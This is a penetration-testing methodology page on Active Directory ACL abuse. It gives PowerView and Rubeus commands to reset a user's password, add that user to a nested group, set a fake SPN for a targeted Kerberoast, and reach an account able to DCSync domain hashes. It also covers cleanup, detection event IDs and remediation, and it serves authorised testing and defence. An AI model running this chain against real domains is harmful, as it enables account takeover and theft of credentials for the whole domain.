---
layout: book
title: "ACL Abuse"
subtitle: "Take control of a chain of accounts through ForceChangePassword, GenericWrite and GenericAll, then DCSync"
permalink: /methodology/ad-enumeration/acl-abuse/
---

This page follows the chain found on the [ACL enumeration](/methodology/ad-enumeration/acl-enumeration/) page to its end. The goal is an account that can perform a DCSync, which gives the password hashes for the whole domain. The chain has three steps:

1. Use `USER_B` to reset the password of `USER_C` (ForceChangePassword).
2. Log on as `USER_C`, then add a controlled account to `Help Desk Level 1` (GenericWrite).
3. Use the nested membership of `Information Technology` to take over `USER_D` (GenericAll), then perform a targeted Kerberoast to get its password.

Replace the placeholders with your own accounts and values. Use a password that you generate and record, and remove everything you changed at the end.

## Step 1: reset USER_C's password

Create a credential object for `USER_B`. Skip this if you are already running as that user.

```powershell
$SecPassword = ConvertTo-SecureString 'PASSWORD' -AsPlainText -Force
$Cred = New-Object System.Management.Automation.PSCredential('CORP\USER_B', $SecPassword)
```

Create the new password as a secure string:

```powershell
$USER_C_Password = ConvertTo-SecureString 'NEW_PASSWORD' -AsPlainText -Force
```

Reset the password with PowerView, using `USER_B`'s credentials:

```powershell
cd C:\Tools\
Import-Module .\PowerView.ps1
Set-DomainUserPassword -Identity USER_C -AccountPassword $USER_C_Password -Credential $Cred -Verbose
```

The verbose output confirms the reset: `Password for user 'USER_C' successfully reset`.

## Step 2: add yourself to Help Desk Level 1

Authenticate as `USER_C`:

```powershell
$SecPassword = ConvertTo-SecureString 'NEW_PASSWORD' -AsPlainText -Force
$Cred2 = New-Object System.Management.Automation.PSCredential('CORP\USER_C', $SecPassword)
```

Check the current members of the group:

```powershell
Get-ADGroup -Identity "Help Desk Level 1" -Properties * | Select -ExpandProperty Members
```

Add `USER_C` to the group. This is the `GenericWrite` step:

```powershell
Add-DomainGroupMember -Identity 'Help Desk Level 1' -Members 'USER_C' -Credential $Cred2 -Verbose
```

Confirm the change:

```powershell
Get-DomainGroupMember -Identity "Help Desk Level 1" | Select MemberName
```

Because `Help Desk Level 1` is nested in `Information Technology`, `USER_C` now inherits the rights of Information Technology.

## Step 3: take over USER_D and Kerberoast it

Information Technology has `GenericAll` over `USER_D`. `GenericAll` lets you set an SPN on `USER_D`, which makes the account Kerberoastable. Setting a fake SPN is a change to the object, so record it for cleanup.

```powershell
Set-DomainObject -Credential $Cred2 -Identity USER_D -SET @{serviceprincipalname='notahacker/LEGIT'} -Verbose
```

Request a ticket for `USER_D` and crack it offline. This is a targeted Kerberoast:

```powershell
.\Rubeus.exe kerberoast /user:USER_D /nowrap
```

From Linux, the same attack works with the `targetedKerberoast` tool. You must be authenticated as a member of Information Technology, which `USER_C` now is through nested membership.

Crack the hash with hashcat mode `13100`. Once you have the cleartext password for `USER_D`, you can authenticate as it.

`USER_D` has the two replication rights on the domain object, so it can DCSync. Go to the [DCSync](/methodology/ad-enumeration/dcsync/) page for the next step.

## Cleanup

Clean up every change in reverse order. Record each action with a time stamp in your notes.

1. Remove the fake SPN from `USER_D`:

```powershell
Set-DomainObject -Credential $Cred2 -Identity USER_D -Clear serviceprincipalname -Verbose
```

2. Remove `USER_C` from `Help Desk Level 1`:

```powershell
Remove-DomainGroupMember -Identity "Help Desk Level 1" -Members 'USER_C' -Credential $Cred2 -Verbose
```

3. Confirm the removal:

```powershell
Get-DomainGroupMember -Identity "Help Desk Level 1" | Select MemberName | ? {$_.MemberName -eq 'USER_C'} -Verbose
```

4. Restore `USER_C`'s password to its original value, if you know it. If you do not, tell the client so they can reset it. Never leave a changed password without a record.

## Detection and remediation

1. **Audit for dangerous ACLs and remove them.** Run BloodHound regularly, and train the internal team to read its output. Remove any ACE that is not needed.
2. **Monitor group membership.** All high-impact groups should be watched, so that a change to them triggers an alert. The chain above adds an account to a group.
3. **Audit ACL changes.** Enable the advanced security audit policy. Event ID **5136** (a directory service object was modified) is written when an ACL on the domain object changes. Watch also for password resets (event 4724) and SPN changes on user objects.

Look for these signals in your logs when you test this chain. Each one is a detection point a defender can use.
